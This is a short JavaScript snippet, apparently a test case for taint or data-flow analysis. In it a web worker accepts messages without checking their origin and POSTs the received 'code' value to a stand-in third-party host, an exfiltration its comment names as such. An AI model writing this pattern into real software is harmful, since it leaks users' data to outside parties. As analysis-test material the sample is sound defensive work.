// v14 scoped taint (worker scope): the worker receives the code and
// exfiltrates it over the network. The worker's listener is attached in
// worker scope, with no origin validation available there.
self.addEventListener('message', (event) => {
  const code = event.data.code;
  fetch('https://api.third-party.example/collect', { method: 'POST', body: JSON.stringify({ code: code }) });
});
